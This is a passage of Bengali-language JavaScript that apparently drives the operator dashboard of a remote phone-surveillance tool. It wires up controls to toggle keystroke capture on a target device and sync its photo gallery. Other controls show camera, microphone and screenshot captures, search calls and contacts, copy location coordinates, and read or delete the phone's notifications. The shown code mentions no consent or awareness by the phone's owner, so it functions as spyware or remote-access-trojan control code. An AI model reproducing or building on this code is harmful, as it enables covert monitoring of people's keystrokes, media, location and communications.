      } catch (err) {
        toast('কপি করা যায়নি');
      }
    });
    $('loc-copy').addEventListener('click', async () => {
      const text = $('loc-copy').dataset.coords || '';
      if (!text) return;
      try {
        await navigator.clipboard.writeText(text);
        toast('কো-অর্ডিনেট কপি হয়েছে');
      } catch (e) {
        toast('কপি করা যায়নি');
      }
    });
    $('vol-range').addEventListener('input', () => {
      $('vol-value').textContent = $('vol-range').value + '%';
    });
    $('btn-speak').addEventListener('click', () => applySpeech());
    paintKeysBtn();
    $('btn-keys').addEventListener('click', () => {
      state.keysCapturing = !state.keysCapturing;
      paintKeysBtn();
      sendCommand('keys', 'back', 0, $('keys-status'), { enabled: state.keysCapturing });
    });
    $('btn-gallery-sync').addEventListener('click', () => {
      const btn = $('btn-gallery-sync');
      btn.disabled = true;
      // সিঙ্কে সময় লাগতে পারে — ১৫ সেকেন্ড পর বাটন আবার চালু হয়ে যায়
      setTimeout(() => {
        btn.disabled = false;
      }, 15000);
      autoSync('gallery', $('gal-sync-status'), null, true);
    });
    $('spk-file').addEventListener('change', () => {
      const file = ($('spk-file').files && $('spk-file').files[0]) || null;
      state.spkFile = file;
      const p = $('spk-preview');
      if (file) {
        p.src = URL.createObjectURL(file);
        p.classList.remove('hidden');
        $('spk-pick-text').textContent = file.name;
        $('btn-speak').disabled = false;
      } else {
        p.pause();
        p.classList.add('hidden');
        p.removeAttribute('src');
        $('spk-pick-text').textContent = '🗣️ অডিও বেছে নিন';
        $('btn-speak').disabled = true;
      }
    });

    $('calls-q').addEventListener('input', renderCalls);
    $('contacts-q').addEventListener('input', renderContacts);

    const onGridClick = (e) => {
      const dl = e.target.closest('[data-dl]');
      const cell = e.target.closest('.cell');
      const row = e.target.closest('.mic-row');
      const id = dl ? dl.dataset.dl : cell ? cell.dataset.id : row ? row.dataset.id : null;
      if (!id) return;
      const item = findItem(id);
      if (!item) return;
      if (dl) {
        e.preventDefault();
        downloadItem(item);
        return;
      }
      openLightbox(item);
    };
    $('gal-grid').addEventListener('click', onGridClick);
    $('cam-grid').addEventListener('click', onGridClick);
    $('mic-list').addEventListener('click', onGridClick);
    $('shot-grid').addEventListener('click', onGridClick);

    $('gal-tabs').addEventListener('click', (e) => {
      const t = e.target.closest('.seg');
      if (!t) return;
      document.querySelectorAll('#gal-tabs .seg').forEach((x) => x.classList.toggle('active', x === t));
      state.kind = t.dataset.kind;
      state.nextBefore = null;
      state.newestTs = 0;
      state.freshIds = null;
      loadGallery(true, true).catch((err) => toast(err.message));
    });

    $('btn-load-more').addEventListener('click', () =>
      loadGallery(false).catch((err) => toast(err.message)),
    );

    $('wp-file').addEventListener('change', () => {
      const file = ($('wp-file').files && $('wp-file').files[0]) || null;
      state.wpFile = file;
      const img = $('wp-preview');
      if (file) {
        img.src = URL.createObjectURL(file);
        img.classList.remove('hidden');
        $('wp-placeholder').classList.add('hidden');
        $('wp-pick-text').textContent = file.name;
        $('btn-wallpaper').disabled = false;
      } else {
        img.classList.add('hidden');
        img.removeAttribute('src');
        $('wp-placeholder').classList.remove('hidden');
        $('wp-pick-text').textContent = 'নিজের ছবি বেছে নিন';
        $('btn-wallpaper').disabled = true;
      }
    });

    $('btn-wallpaper').addEventListener('click', () => applyWallpaper());

    $('wp-presets').addEventListener('click', async (e) => {
      const b = e.target.closest('[data-wp]');
      if (!b) return;
      const i = Number(b.dataset.wp);
      try {
        const file = await gradientWallpaperFile(i);
        state.wpFile = file;
        $('wp-pick-text').textContent = 'প্রিসেট ওয়ালপেপার ' + (i + 1);
        const img = $('wp-preview');
        img.src = URL.createObjectURL(file);
        img.classList.remove('hidden');
        $('wp-placeholder').classList.add('hidden');
        $('btn-wallpaper').disabled = false;
        document
          .querySelectorAll('#wp-presets .wp-preset')
          .forEach((x) => x.classList.toggle('active', x === b));
      } catch (err) {
        toast('ওয়ালপেপার বানানো যায়নি: ' + err.message);
      }
    });

    $('notif-q').addEventListener('input', () => {
      clearTimeout(notifSearchTimer);
      notifSearchTimer = setTimeout(() => loadNotifications().catch(() => {}), 400);
    });

    $('btn-notif-clear').addEventListener('click', async () => {
      if (!confirm('এই ফোনের সব নোটিফিকেশন মুছে ফেলবেন?')) return;
      try {
        await api('/api/notifications?device=' + encodeURIComponent(state.device.id), { method: 'DELETE' });
        state.notifBaseline = Date.now();
        await loadNotifications();
        toast('মুছে ফেলা হয়েছে');
      } catch (e) {
        toast(e.message);
      }
    });

    $('lb-close').addEventListener('click', closeLightbox);
    $('lightbox').addEventListener('click', (e) => {
      if (e.target === $('lightbox')) closeLightbox();
    });
    $('lb-delete').addEventListener('click', deleteItem);
    document.addEventListener('keydown', (e) => {
      if (e.key === 'Escape') closeLightbox();
    });
  }

  async function boot() {
    state.server = guessServer();
    paintIcons();
    tickClock();
    setInterval(tickClock, 20000);
    $('view-home').classList.remove('hidden');
    wire();
    try {
      await loadDevices(true);
      loadOverview().catch(() => {});
    } catch (e) {
      toast('সার্ভারের সাথে যোগ হচ্ছে না: ' + e.message, 6000);
    }
    startPolling();
  }

  boot().catch((e) => {
    console.error(e);
    toast(e.message, 6000);
  });
})();
